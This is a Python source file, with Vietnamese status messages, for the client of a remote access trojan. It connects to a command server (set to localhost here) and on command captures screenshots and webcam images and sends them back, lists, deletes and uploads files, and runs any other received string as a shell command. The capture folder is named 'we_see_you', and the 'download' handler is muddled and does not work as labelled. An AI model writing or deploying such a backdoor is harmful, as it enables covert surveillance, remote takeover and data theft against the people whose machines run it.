import socket
import os
import subprocess
import cv2
import pyautogui
import platform
import struct
from datetime import datetime
import time 

CLIENT_CAPTURE_FOLDER = "we_see_you"
if not os.path.exists(CLIENT_CAPTURE_FOLDER):
    os.makedirs(CLIENT_CAPTURE_FOLDER)

def start_client():
    my_name = platform.node() 
    
    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    
    print(f"Client ({my_name}) đang tìm kiếm Server...")
    while True:
        try:
            client.connect(('127.0.0.1', 9999))
            print("Đã kết nối thành công với Server!")
            break 
        except ConnectionRefusedError:
            print("Server chưa sẵn sàng. Đang thử kết nối lại sau 1 giây...")
            time.sleep(1)
    # ---------------------------
    
    # Send name to server
    client.send(my_name.encode())

    while True:
        try:
            # Nhận lệnh từ server
            data = client.recv(1024).decode()
            if not data or data.lower() == 'exit': break

            if data == 'calc':
                subprocess.Popen('calc.exe')
                client.send("Opened Calculator!".encode())

            elif data == 'screen':
                screenshot = pyautogui.screenshot()
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                filename = f"{CLIENT_CAPTURE_FOLDER}/screen_{timestamp}.png"
                screenshot.save(filename)
                with open(filename, "rb") as f:
                    data_bytes = f.read()
                client.send(struct.pack("!I", len(data_bytes))) 
                client.sendall(data_bytes)
                print(f"Saved screen to: {filename}")

            elif data == 'webcam':
                cam = cv2.VideoCapture(0)
                ret, frame = cam.read()
                if ret:
                    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                    filename = f"{CLIENT_CAPTURE_FOLDER}/webcam_{timestamp}.jpg"
                    _, img_enc = cv2.imencode('.jpg', frame)
                    data_bytes = img_enc.tobytes()
                    with open(filename, "wb") as f:
                        f.write(data_bytes)
                    client.send(struct.pack("!I", len(data_bytes)))
                    client.sendall(data_bytes)
                    print(f"Saved webcam to: {filename}")
                cam.release()

            elif data.startswith('cd '):
                try:
                    os.chdir(data[3:].strip())
                    client.send(f"Changed directory to: {os.getcwd()}".encode())
                except Exception as e:
                    client.send(str(e).encode())

            elif data == 'dir':
                files = os.listdir('.')
                client.send("\n".join(files).encode())

            elif data == 'delete':
                filename = client.recv(1024).decode()
                try:
                    os.remove(filename)
                    client.send(f"Deleted {filename} successfully.".encode())
                except Exception as e:
                    client.send(str(e).encode())

            elif data == 'download':
                filename = client.recv(1024).decode()
                try:
                    with open(filename, "rb") as f:
                        size = struct.unpack("!I", client.recv(4))[0]
                        data_bytes = client.recv(size)
                        client.send(struct.pack("!I", size)) 
                        client.sendall(data_bytes)
                except Exception as e:
                    client.send(str(e).encode())

            elif data == 'upload':
                filename = client.recv(1024).decode()
                try:
                    with open(filename, "rb") as f:
                        data_bytes = f.read()
                    client.send(struct.pack("!I", len(data_bytes)))
                    client.sendall(data_bytes)
                    client.send("Upload successful.".encode())
                except Exception as e:
                    client.send(str(e).encode())

            else:
                try:
                    output = subprocess.check_output(data, shell=True, stderr=subprocess.STDOUT)
                    client.send(output if output else "Command executed successfully.".encode())
                except Exception as e:
                    client.send(str(e).encode())
        except Exception as e:
            print(f"Connection error: {e}")
            break

    client.close()
    print("Disconnected from Server.")

if __name__ == "__main__":
    start_client()
